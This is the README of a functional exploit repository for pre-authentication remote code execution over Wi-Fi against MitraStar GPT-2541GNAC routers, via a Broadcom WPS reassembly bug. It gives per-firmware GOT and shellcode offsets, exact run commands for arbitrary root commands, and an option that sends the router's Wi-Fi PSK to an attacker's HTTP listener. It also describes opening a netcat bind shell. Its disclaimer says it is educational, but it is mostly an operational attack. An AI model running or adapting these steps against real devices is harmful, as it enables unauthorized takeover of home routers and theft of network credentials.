# Broadcom WPS — pre-auth RCE (blind GOT hijack)

![MitraStar GPT-2541GNAC HGU](media/device.png)

Pre-authentication remote code execution against the **MitraStar GPT-2541GNAC**
HGU (Broadcom BMIPS4350 / MIPS32r1) over Wi-Fi, exploiting the WPS fragment
reassembly in the `wps_monitor` daemon.

The chain runs **100% over the air**, with no credentials and no memory leak /
ASLR dependency:

```
fake WPS session  →  poison 2 fragments  →  hijack GOT[memcpy] (TR wrap)
                  →  static shellcode in .bss  →  fork+setsid+execve("/bin/sh -c CMD")
```

Based on the **WPSplinter** research by Quentin Kaiser (*"Exploiting Broadcom
WiFi Across eCos and Linux"*, Hexacon 2026 — *"One Parser, Two Bugs, Many
Routers"*), ported and extended with a leak-free static-shellcode chain.

---

## ⚠️ Legal notice

> This proof-of-concept **is functional** and is published for **educational
> purposes only**. Do not use it against any network or device without
> **explicit authorization**. Using it against third-party devices is illegal.

---

## Demos

Two real runs against a lab router (`b78`), recorded with
[asciinema](https://asciinema.org/). Each one ships as an asciicast (`.cast`,
for uploading to asciinema.org), an animated GIF and an MP4.

### 1. PSK exfiltration — `demo_wps.*`

Three panes: the exploit (left), `tcpdump` on the management interface (top
right) and the exfil listener (bottom right). The marker ICMP, the exfil `GET`
carrying the PSK, and the `setsid` child ICMP (+6 s) are all visible.

![Broadcom WPS blind exploit — PSK exfil](media/demo_wps.gif)

### 2. RCE + interactive netcat shell — `demo_rce.*`

Four panes: the exploit (left), the exfil listener, the TFTP server and an
attacker `nc` client. A **single** exploit run first exfils `Uid: 0` (arbitrary
root command execution) and then stages a busybox over TFTP and opens a bind
shell (`nc -l -p 2323 -e /bin/sh`). The attacker connects and runs `id`,
`uname -a`, …

![Broadcom WPS blind exploit — RCE + nc shell](media/demo_rce.gif)

> To embed the interactive player, upload the matching `.cast` to asciinema.org
> (`asciinema upload media/demo_rce.cast`) and link the resulting recording.

---

## Files

| File | Purpose |
|---|---|
| `exploit_blind.py` | **The exploit for the latest firmware** (`ES_g8.4_100VNJ0b78`). |
| `exploit_blind_b54.py` | The exploit for the older build (`VES_g3.5_100VNJ0b54_7`). |
| `libs/wps_tx.py` | 802.11 / EAPOL radio layer (frame construction, sniffer). |
| `libs/wps_session.py` | WPS session constants + ASSOC body builder. |
| `exfil_listener.py` | HTTP listener (`:8080`) that prints each GET — the WiFi PSK travels in the URL path. |
| `media/device.png` | Photo of the target device (shown above). |
| `media/demo_wps.{gif,mp4,cast}` | Demo 1: PSK exfil (GIF embedded above; `.cast` for asciinema.org). |
| `media/demo_rce.{gif,mp4,cast}` | Demo 2: RCE + interactive `nc` shell (GIF embedded above; `.cast` for asciinema.org). |
| `README.md` | This file. |

### Naming

- **`exploit_blind.py` targets the latest firmware (`b78`)** — the build an ISP
  pushes to everyone, so it is the default.
- **`exploit_blind_b54.py`** targets the older `b54` build specifically.

Both share the exact same logic; they only differ in the static offsets baked
into each file.

### Offset table

| Symbol | `b78` (`exploit_blind.py`) | `b54` (`exploit_blind_b54.py`) |
|---|---|---|
| `SM` (eap_sm) | `0x437C00` | `0x437C10` |
| `FRAGS` (SM+0x814) | `0x438414` | `0x438424` |
| `SHELLCODE` (SM+0x888) | `0x438488` | `0x438498` |
| `msg_to_send` (SM+0x10) | `0x437C10` | `0x437C20` |
| `GOT[memcpy]` | `0x435AEC` | `0x435AFC` |
| `GOT[strchr]` (frag_size, dormant) | `0x435894` | `0x4358A4` |
| `GOT[fscanf]` (V, dormant) | `0x435880` | `0x435890` |
| `parse_msg` (callback) | `0x408A60` | `0x408A70` |
| `send_data` (callback) | `0x408B14` | `0x408B24` |

(`b78` is a clean `-0x10` shift of `b54`.)

---

## Prerequisites

- A Wi-Fi adapter that supports **monitor mode** + frame injection (tested with
  an AR9271 / `ath9k_htc`).
- Linux with `sudo` (raw sockets + monitor mode).
- Python 3 and **Scapy**:

  ```bash
  pip install scapy
  ```

## 1. Put the radio in monitor mode (on the AP's channel)

```bash
sudo ip link set <iface> down
sudo iw dev <iface> set type monitor
sudo ip link set <iface> up
sudo iw dev <iface> set channel <ap_channel>   # e.g. 7
iw dev <iface> info                            # must show: type monitor, channel N
```

The exploit does **not** set monitor mode or the channel for you — the radio
must already be on the AP's channel.

## 2. (Optional) Start the exfil listener

In a separate terminal, if you plan to use `--exfil`:

```bash
python3 exfil_listener.py      # listens on 0.0.0.0:8080
```

## 3. Run the exploit

Default stock payload (the router pings you 3 times — nothing is uploaded to it):

```bash
sudo python3 exploit_blind.py <iface> <ap_mac> \
    --ssid <target_ssid> --channel <n> --ping-target <your_ip>
```

Exfil the main WiFi PSK (`wl0_wpa_psk`) as an HTTP GET to your listener:

```bash
sudo python3 exploit_blind.py <iface> <ap_mac> \
    --ssid <target_ssid> --channel <n> --ping-target <your_ip> \
    --exfil http://<your_ip>:8080/e
```

Arbitrary command (recon, etc.):

```bash
sudo python3 exploit_blind.py <iface> <ap_mac> \
    --ssid <target_ssid> --channel <n> --cmd "nvram show | wc -c"
```

For the older `b54` firmware, replace `exploit_blind.py` with
`exploit_blind_b54.py` (same arguments).

Dry-run (prints the payload and offsets, injects nothing):

```bash
sudo python3 exploit_blind.py <iface> <ap_mac> --ssid X --channel 7 \
    --ping-target 1.2.3.4 --dry-run
```

### Success signature

The "without FACK / daemon quiet" ending is the **good** outcome — it means the
`memcpy` jumped to the shellcode and the daemon stopped answering. Verify the
payload with a capture on your management interface (e.g. `tcpdump -ni <iface>
icmp`), or the exfil listener.

> ⚠️ The hijack leaves the entity looped, so **reboot the target between runs**.

---

## Arguments

| Argument | Meaning |
|---|---|
| `<iface>` | Monitor-mode interface (positional). |
| `<ap_mac>` | Target AP BSSID (positional, `aa:bb:...`). |
| `--ssid NAME` | Target SSID (required; baked into the ASSOC request). |
| `--channel N` | AP channel (required; baked into the ASSOC DS parameter, must match the radio). |
| `--ping-target IP` | IP to ping with the default payload and the `--exfil` marker. |
| `--sta MAC` | Spoofed station MAC (defaults to the interface MAC). |
| `--cmd CMD` | Arbitrary shell one-liner (overrides the default ping). |
| `--exfil URL` | Read `wl0_wpa_psk` and send it as `GET URL/$KEY`. |
| `--dry-run` | Print the payload and offsets without injecting. |

---

## How it works (short)

1. Open a fake WPS session over the air (open auth + ASSOC without RSNE +
   EAPOL-Start + the exact WFA identity) until `WSC_START`.
2. Send a valid M1 and wait for M2D.
3. Poison the reassembly buffer (2 fragments): the shellcode lands at
   `msg[102] → SM+0x888` in the executable `.bss`, and the counter block at
   `SM+0x1014` is patched with `TBR=0xFFFFFFFF` and a wrapped `TR`.
4. A continuation copy with `TR=0xFFFFD6D6` writes `SHELLCODE` into
   `GOT[memcpy]`.
5. The next `memcpy` jumps to the shellcode, which does
   `fork()+setsid()+execve()` (the `setsid` escapes the `killpg` that `smd`
   fires when the entity dies).

## Credits

- **Quentin Kaiser** — WPSplinter: *"Exploiting Broadcom WiFi Across eCos and
  Linux"* (Hexacon 2026); article *"One Parser, Two Bugs, Many Routers"*.
  https://quentinkaiser.be/security/2026/10/16/one-parser-two-bugs/
- Port, blind (leak-free) chain and shellcode: this repository.
